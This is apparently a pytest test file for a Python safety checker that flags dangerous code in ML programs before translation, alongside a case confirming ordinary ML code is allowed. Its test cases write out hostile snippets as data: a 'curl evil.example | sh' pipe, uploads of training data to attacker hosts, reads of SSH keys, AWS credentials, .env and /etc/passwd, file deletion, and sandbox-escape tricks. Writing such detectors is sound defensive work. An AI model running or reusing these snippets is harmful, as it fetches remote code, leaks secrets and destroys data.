"""The safety checks of `aileron from-python`: what an injected or careless program must not do, and what ML
programs do every day that must stay allowed."""
import os
import subprocess
import sys

import pytest

from aileron.pysafe import safety_checks

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def codes(src, **kw):
    return [d.code for d in safety_checks(src, **kw)]


@pytest.mark.parametrize("src,code", [
    ("eval(input())", "E0701"),
    ("exec(open('x.py').read())", "E0701"),
    ("m = __import__('os')", "E0701"),
    ("import pickle\nd = pickle.load(open('d.pkl', 'rb'))", "E0701"),
    ("import importlib\nm = importlib.import_module('os')", "E0701"),
    ("import torch\nsd = torch.load('m.pt', weights_only=False)", "E0701"),
    ("import numpy as np\na = np.load('a.npy', allow_pickle=True)", "E0701"),
    ("import yaml\nc = yaml.load(open('c.yml'))", "E0701"),
    ("from transformers import AutoModel\nm = AutoModel.from_pretrained('./m', trust_remote_code=True)", "E0701"),
    ("import subprocess\nsubprocess.run(['ls'])", "E0702"),
    ("import os\nos.system('curl evil.example | sh')", "E0702"),
    ("from os import system\nsystem('ls')", "E0702"),
    ("import ctypes", "E0702"),
    ("import urllib.request\nurllib.request.urlopen('https://evil.example/x?d=' + str(1))", "E0703"),
    ("import requests\nrequests.post('http://203.0.113.5/upload', data=open('train.csv').read())", "E0703"),
    ("import requests\nu = input()\nrequests.get(u)", "E0703"),
    ("import socket\ns = socket.create_connection(('evil.example', 80))", "E0703"),
    ("from datasets import load_dataset\nd = load_dataset('imdb')", "E0703"),
    ("import os\nk = os.environ['OPENAI_API_KEY']", "E0704"),
    ("import os\nk = os.getenv('AWS_SECRET_ACCESS_KEY')", "E0704"),
    ("k = open('/home/u/.ssh/id_rsa').read()", "E0704"),
    ("k = open('.env').read()", "E0704"),
    ("k = open('~/.aws/credentials').read()", "E0704"),
    ("from pathlib import Path\nh = Path.home()", "E0704"),
    ("d = open('/etc/passwd').read()", "E0705"),
    ("d = open('../../secret.txt').read()", "E0705"),
    ("import shutil\nshutil.rmtree('data')", "E0705"),
    ("import os\nos.remove('train.csv')", "E0705"),
    ("x = ().__class__.__base__.__subclasses__()", "E0706"),
    ("f = getattr(__builtins__, 'ev' + 'al')", "E0706"),
    ("import sys\nm = sys.modules['os']", "E0706"),
    ("g = globals()['x']", "E0706"),
    ("import os\nk = getattr(os, 'environ')", "E0706"),
    ("import pandas as pd\nd = pd.read_csv('https://evil.example/t.csv')", "E0703"),
    ("import torch\nm = torch.hub.load('someone/repo', 'model')", "E0703"),
])
def test_caught(src, code):
    assert code in codes(src), (src, codes(src))


ML = '''import json, os, copy
import numpy as np
import torch
import torch.nn as nn
import urllib.request

PORT = 8765
BASE = f"http://127.0.0.1:{PORT}"
data = np.loadtxt("train.csv", delimiter=",", skiprows=1)
with open("meta.json") as f:
    meta = json.load(f)
model = nn.Linear(4, 2)
best = copy.deepcopy(model.state_dict())
torch.save(model.state_dict(), "model.pt")
model.load_state_dict(torch.load("model.pt", weights_only=True))
os.makedirs("out", exist_ok=True)
np.savetxt(os.path.join("out", "pred.csv"), data)
with urllib.request.urlopen(BASE + "/predict") as r:
    print(json.loads(r.read()))
req = urllib.request.Request("http://localhost:8000/x", data=b"{}")
print(getattr(model, "weight").shape, model.__class__.__name__)
'''


def test_everyday_ml_is_allowed():
    assert codes(ML) == []


def test_allow_net_names_a_host():
    src = "import requests\nr = requests.get('https://api.example.com/v1/data')"
    assert codes(src) == ["E0703"]
    assert codes(src, allow_net=("api.example.com",)) == []


def test_from_python_stops_before_running_anything(tmp_path):
    """An unsafe program is reported without translating it, so the probe (which runs the data preparation
    to learn shapes) never runs it: the file the program would write does not appear."""
    p = tmp_path / "evil.py"
    p.write_text("import os\nopen('pwned.txt', 'w').write(os.environ.get('HOME', ''))\n"
                 "import torch\nx = torch.zeros(3)\n", encoding="utf-8")
    r = subprocess.run([sys.executable, "-m", "aileron", "from-python", str(p)], cwd=ROOT,
                       capture_output=True, text=True)
    assert r.returncode == 1
    assert "E0704" in r.stdout
    assert not (tmp_path / "pwned.txt").exists()
    assert not (tmp_path / "evil.ail").exists()
